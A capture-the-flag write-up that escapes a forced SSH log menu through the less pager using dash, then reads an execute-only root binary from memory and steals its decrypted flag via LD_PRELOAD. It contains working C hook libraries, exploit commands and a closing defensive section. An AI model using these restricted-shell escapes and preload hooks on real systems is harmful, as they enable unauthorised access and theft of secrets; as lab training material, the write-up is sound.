# Osu — restricted shell escape → read an execute-only binary from its own memory

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | Turning the Tide |
| **Category** | OS Exploitation (OX) |
| **Difficulty** | Proficient · 210 pts |
| **Target** | `10.5.128.157:2222` — Debian 12 container, SSH forced-menu |
| **Flag** | `FLAG{0s_3xpl0itat1on_P@th_FTW}` |

**Print edition:** [`pdf/osu.pdf`](../pdf/osu.pdf)


## TL;DR

A "Relay" host gives low-level staff a log-management account forced into a three-option menu
(`limited_shell.sh`) that can only view `syslog`/`dmesg` and delete a log. The menu runs `less` with
`SHELL=/bin/bash`, so the pager's `!` command hands out a real prompt — but `!bash` is guarded by a
`.bash_profile` trap, and `!dash -c '…'` is not. The privesc target is not root: it is
`/home/ctfuser/flag_writer`, a root-owned *execute-only* (`0111`) C++ binary that AES-128-CBC-decrypts
the flag and writes it to `/dev/null`. We read the unreadable binary from its own memory via an
`LD_PRELOAD` constructor, then hooked `write()` to copy the plaintext before it was destroyed.

## The brief

> On a Relay server — one of the front and captured hosts The Broadcaster runs its campaign through —
> the account boundaries have come loose. Low-level employees who should only be able to look at log
> files and manage them are somehow getting full access to the system, and even doing fancy debugging
> type tasks. The taskforce wants that path walked and understood before the Relay reuses it
> elsewhere. Get in on the staff account and climb the same way they do. SSH in with `ctfuser:ctfpass`
> and see if you can figure out what they are doing.

**Flag format:** `FLAG{f1ag_f0r8t}` · **Skills:** restricted-shell escape, execute-only binary, LD_PRELOAD, memory dump, syscall hooking

## What we were looking at

| Item | Detail |
|---|---|
| Target | `10.5.128.157:2222` (SSH) — Debian 12 container `00252b9523a4` |
| Service | SSH forced-command into `/home/ctfuser/limited_shell.sh` (root:root 0755) |
| Supplied artefacts | none — the account and the box are the artefact |
| Credentials | `ctfuser` / `ctfpass` |

`sshd_config` has `Match User ctfuser / ForceCommand …` and `AllowTcpForwarding no`, so everything must
be driven through a pty (pexpect + `sshpass`) — `ssh host 'cmd'` loops on `Invalid choice` forever
without a tty.

## Attack chain at a glance

```text
 [1] Forced menu shell        ctfuser → limited_shell.sh ; SHELL=/bin/bash less "$LOGDIR/syslog"
      │  the pager's "!" prompt is a shell ; "!bash" is blocked by a root .bash_profile
      │  "!dash -c '…'" is NOT (dash never reads .bash_profile)
      ▼
 [2] Root is a decoy          sudo -n -l = (ALL) NOPASSWD: /bin/false ; sudo 1.9.13p3 (too old)
      │  no SUID, no caps, no writable cron, /etc/shadow and /root unreadable
      ▼
 [3] The real target          ---x--x--x root /home/ctfuser/flag_writer (execute-only, not setuid)
      │  LD_PRELOAD honoured → constructor(101) memcpy's the binary's r--p/r-xp pages
      ▼
 [4] Dump shows               EVP_aes_128_cbc ; "Failed to write to /dev/null"
      │  the binary AES-128-CBC-decrypts the flag and throws it into /dev/null
      │  renaming /dev/null aborts it → hook write(fd>2) and mirror it
      └─▶ FLAG{0s_3xpl0itat1on_P@th_FTW}
```

## Reconnaissance

1. Land in the wrapper and read it (it is world-readable).

```bash
$ sshpass -p ctfpass ssh -p 2222 ctfuser@10.5.128.157
==== Log Menu ====
1. View syslog
2. View dmesg
3. Delete a log file
4. Exit
>
```

```bash
1) SHELL=/bin/bash less "$LOGDIR/syslog" ;;
2) SHELL=/bin/bash less "$LOGDIR/dmesg" ;;
3) read -p "Filename: " fname ; rm -f "$LOGDIR/$fname" ; echo "Deleted $fname" ;;
```

**Read:** the pager runs under `$SHELL`, and `less`'s `!` command executes `$SHELL -c` — the escape
surface. The home directory holds the interesting object:

```text
---x--x--x 1 root root    45488  flag_writer       <- execute-only, root-owned
-rwxr-xr-x 1 root root      710  limited_shell.sh
```

2. Enumerate the traps. `/home/ctfuser/logs/syslog` claims a CRON job ran as `ctfuser`, but no cron
daemon runs (PID 1 is `sshd -D`) — narrative, not data. `.bash_profile` (root-owned) ends with
`echo "Nice try"; exec /usr/bin/script -qfc …/limited_shell.sh /dev/null`, so `!bash` just returns to
the menu.

3. Close the classic root vectors: `sudo -n -l` gives only `(ALL) NOPASSWD: /bin/false` (a decoy);
sudo 1.9.13p3 is not vulnerable to CVE-2025-32463; no custom SUID, no writable files outside
`/home/ctfuser`, no cron/systemd; `/etc/shadow` and `/root` unreadable. The only privileged object on
the box is `flag_writer` in a **user-writable directory**.

## The investigation

### Hypothesis 1 — break out to bash

`!bash` failed with the `"Nice try"` guard. But the guard only covers the bash path: `!dash -c '…'`
works because dash does not read `.bash_profile`. That one line turned a parked account into a working
shell.

### Hypothesis 2 — root is the goal

Every classic vector came back clean. The *only* root-owned object in a user-writable directory was
`flag_writer`, so the challenge had to be about that file — and the flag format plus the name
`flag_writer` corroborate it. The privesc is not to root; it is to the data the root binary destroys.

### Hypothesis 3 — read the execute-only binary

`cat` on `0111` is `Permission denied`. The strings inside `flag_writer` (recovered after dumping)
showed `EVP_aes_128_cbc` + `/dev/null` + a 30-byte-looking payload: the "correct" answer is not to
replicate the AES routine, it is to catch the plaintext on its way out. Hooking `open()` to rename
`/dev/null` failed loudly (`Failed to open /dev/null`, exit 1) — the binary *checks* that open. Hooking
`write()` is invisible to it.

### Hypothesis 4 — intercept at the syscall, not the file

`0111` blocks `open()` but not `execve()`, so the file can be read *as the process's own memory* where
Unix file permissions do not apply. We tried three rungs in cost order: (a) ptrace + `PTRACE_PEEKDATA`,
(b) `/proc/pid/mem` of a stopped tracee, and (c) an `LD_PRELOAD` constructor with `memcpy` from the
mapped image. Rungs (a)/(b) died because the target ends up non-dumpable — the tracee vanishes before
`/proc/<pid>/maps` can be opened, and `/proc/self/mem` is `EACCES` even while `LD_PRELOAD` is still
honoured. Rung (c) sidesteps procfs entirely: `memcpy` from an `r--p` mapping always works inside the
process.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| `!bash`, `!bash -i` | `"Nice try"` then back to the menu | `.bash_profile` guards only the bash path |
| Reverse shells | blocked by `block_outbound.sh` iptables + `AllowTcpForwarding no` | exfiltration must stay in-band |
| `rm -f "$LOGDIR/$fname"` path traversal | quoted, runs as `ctfuser` | no root write via the delete menu |
| `sudo -u#-1 /bin/false`, `-R`, `EDITOR` sudoedit CVEs | inapplicable to `/bin/false`-only at 1.9.13p3 | sudo is a dead end |
| ptrace dumper against `flag_writer` | tracee gone before `/proc/<pid>/maps` opens; `/proc/self/mem` EACCES | the process ends up non-dumpable |
| Redirect `/dev/null` via `open` hook | program aborts (`Failed to open /dev/null`) | the binary validates that specific open |

The pattern: every "authenticate or escalate to root" path was a decoy, and the file itself resisted
both static reading and `open()` redirection — leaving only "become the process and sit between it and
the kernel".

## The breakthrough

`0111` blocks `open()` but not `execve()`. The trick is to read the file *as the process's own memory*,
where Unix file permissions do not apply. An `LD_PRELOAD` constructor (the binary is not setuid, so
preload is honoured) can `memcpy` straight out of its own `r--p` mappings — no `/proc/self/mem`, no
ptrace — and a `write()` hook can mirror the decrypted flag to a file before it reaches `/dev/null`.
Two details made it reliable: `constructor(101)` (lowest user priority, runs before the program's own
constructors) and filtering the maps by the `EXE` path rather than by address.

## Exploitation

### 1. Menu → shell (same pty, repeated `!dash` lines)

```text
> 1                     # opens `less logs/syslog`
!dash -c 'id'           # less runs $SHELL -c ... ; dash ignores .bash_profile
uid=1000(ctfuser) gid=1000(ctfuser) groups=1000(ctfuser)
```

### 2. Read the unreadable: LD_PRELOAD self-dump

```c
/* x.c — gcc -shared -fPIC -o x.so x.c   (constructor(101) = earliest user priority) */
__attribute__((constructor(101))) static void g(void){
  char ln[512],pm[8],buf[8192]; unsigned long a,b;
  const char*e=getenv("EXE"),*p=getenv("OUT");
  FILE*f=fopen("/proc/self/maps","r"); FILE*o=fopen(p,"wb");
  while(fgets(ln,512,f)){ if(sscanf(ln,"%lx-%lx %7s",&a,&b,pm)!=3) continue;
    if(!strstr(ln,e)||pm[0]!='r') continue;
    for(unsigned long x=a;x<b;x+=sizeof buf){ int n=(b-x)>sizeof buf?sizeof buf:(int)(b-x);
      memcpy(buf,(void*)x,n);            /* direct read: no /proc/self/mem needed */
      fwrite(buf,1,n,o); } }
  fclose(o); }
```

```text
!dash -c 'LD_PRELOAD=/home/ctfuser/x.so EXE=flag_writer OUT=/home/ctfuser/fw.dump /home/ctfuser/flag_writer'
[diag] map 563b851b1000-563b851b3000 r--p ... /home/ctfuser/flag_writer
[diag] map 563b851b3000-563b851b6000 r-xp ... /home/ctfuser/flag_writer
[diag] map 563b851b6000-563b851b8000 r--p ... /home/ctfuser/flag_writer
!dash -c 'strings -n 5 /home/ctfuser/fw.dump | head -70'
```

### 3. Steal the write instead of the file

```c
/* w.c — gcc -shared -fPIC -o w.so w.c */
ssize_t write(int fd,const void*b,size_t n){
  static ssize_t(*o)(int,const void*,size_t); static int(*oo)(const char*,int,...); static int lf=-2;
  if(!o){o=dlsym(RTLD_NEXT,"write");oo=dlsym(RTLD_NEXT,"open");}
  ssize_t r=o(fd,b,n);
  if(fd>2&&lf!=-1){                                  /* fd 3+ = the /dev/null handle */
    if(lf==-2)lf=oo("/home/ctfuser/capture.bin",O_WRONLY|O_CREAT|O_TRUNC|O_APPEND,0644);
    if(lf>=0)o(lf,b,n); }
  return r; }
```

```text
!dash -c 'cd /home/ctfuser; rm -f capture.bin; LD_PRELOAD=/home/ctfuser/w.so ./flag_writer'
RC=0
!dash -c 'ls -l /home/ctfuser/capture.bin; cat /home/ctfuser/capture.bin'
-rw-r--r-- 1 ctfuser ctfuser 30 Nov 25 05:31 /home/ctfuser/capture.bin
FLAG{0s_3xpl0itat1on_P@th_FTW}
```

## Capturing the flag

```text
FLAG{0s_3xpl0itat1on_P@th_FTW}
```

30 bytes — exactly the length of the flag, and matching the decrypted buffer length implied by the
binary's own "Failed to write" branch. The write to `/dev/null` happened as designed; it just landed in
our file first. Nothing in the chain relied on the planted `syslog` narrative or on the assumption that
the flag lived in `/root`.

## How we solved it — reasoning

- **The account is the vulnerability surface, not the network.** The wrapper source was world-readable,
  so the whole menu logic — including `SHELL=/bin/bash less` — was legible immediately; the pager escape
  was the intended foothold, not a guess.
- **`!bash` failing was a signal, not a wall.** The `.bash_profile` guard proved the author expected a
  shell breakout and hardened only the obvious path; a different `$SHELL` consumer (`dash`) is the
  textbook bypass because only bash reads that file.
- **Root was a dead end, and the metadata said so.** All nine classic vectors came back clean; the
  sudo rule pointing at `/bin/false` is a decoy. The only root-owned object in a user-writable
  directory was `flag_writer`, so the challenge had to be about that file.
- **Execute-only is not read-only to a debugger.** `0111` blocks `open()` but not `execve()`. The trick
   is to read the file *as the process's own memory*, where Unix file permissions do not apply. We
   tried three rungs in order of cost: (a) ptrace + `PTRACE_PEEKDATA`, (b) `/proc/pid/mem` of a stopped
   tracee, (c) an `LD_PRELOAD` constructor with `memcpy` from the mapped image. Rungs (a)/(b) died
   because the target ends up non-dumpable (the tracee vanishes and `/proc/self/mem` is `EACCES` while
   `LD_PRELOAD` is still honoured); rung (c) sidesteps procfs entirely — `memcpy` from an `r--p` mapping
   always works inside the process. Two details mattered: use `constructor(101)` (lowest user priority
   runs first, so the program's own constructors cannot close the door first) and filter maps by the
   `EXE` path, not by address.
- **The strings told us the flag was being destroyed, so we moved the interception point.** Hooking
  `write()` is invisible to the binary: the call still succeeds, the fd still points at `/dev/null`,
  and our copy is taken first.

## Traps and gotchas

- **`!bash` is a trap** — use `!dash -c '…'`, which does not read `.bash_profile`.
- **No tty means no menu** — `ssh host 'cmd'` loops on `Invalid choice`; drive it through a pty.
- **ptrace and `/proc/self/mem` fail** on a non-dumpable tracee; the `LD_PRELOAD` self-`memcpy` is the
  primitive that actually works.
- **Use `constructor(101)`** so the program's own constructors cannot close the door first, and filter
  maps by the `EXE` path, not by address (ASLR moves it every run).
- **Never rename `/dev/null`** — the binary checks that open and exits 1; hook `write()` instead.
- **The capture is exactly 30 bytes with no banner** — the binary does not `printf` the flag; it only
  writes the decrypted buffer, so the file contents *are* the flag and nothing else.

## Defending against this

- **Don't put a shell-capable pager in a forced menu.** Run `less` with `LESSSECURE=1` (which disables
  `!`), or replace the pager with a non-interactive read-only viewer.
- **Don't rely on `.bash_profile` alone for a shell guard** — invoke the restricted shell via
  `ForceCommand` on every login and set the login shell to a program that never execs user `$SHELL`.
- **Strip `LD_PRELOAD` privileges in hardened contexts** — `flag_writer` is not setuid, so preload was
  honoured; a setuid/setgid binary or `no_new_privs` would have closed the hook.
- **Don't decrypt a secret and throw it away in-process.** If the flag must be checked, compare a hash
  rather than materialising the plaintext, and never `write()` it anywhere — even to `/dev/null`.
- **Make execute-only binaries genuinely unreadable to their own process** by sealing the secret with a
  key held outside the binary, so a memory dump of the code doesn't leak the data it operates on.
- **Run the flag writer setuid or under `no_new_privs`** so `LD_PRELOAD` is ignored — the entire
  read-from-memory trick depends on the loader honouring preload for a non-setuid binary.

## Appendix — file map

| Path | Mode | Role |
|---|---|---|
| `/home/ctfuser/limited_shell.sh` | 0755 root | forced menu; pager runs `$SHELL` |
| `/home/ctfuser/.bash_profile` | 0644 root | `"Nice try"` guard → re-exec menu |
| `/home/ctfuser/flag_writer` | 0111 root | AES-128-CBC decrypt → `/dev/null` |
| `/home/ctfuser/logs/{syslog,dmesg}` | 0644 | planted narrative / genuine boot log |

## Tags

`restricted-shell`, `less-pager-escape`, `execute-only-binary`, `ld-preload`, `memory-dump`, `aes-128-cbc`, `write-hook`, `devnull`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance
(`10.5.128.157`), which expired at the end of the event; transcripts are the ones captured during the
solve. The challenge has since been re-published on the ADFCSA 2026 Write-Ups board.*
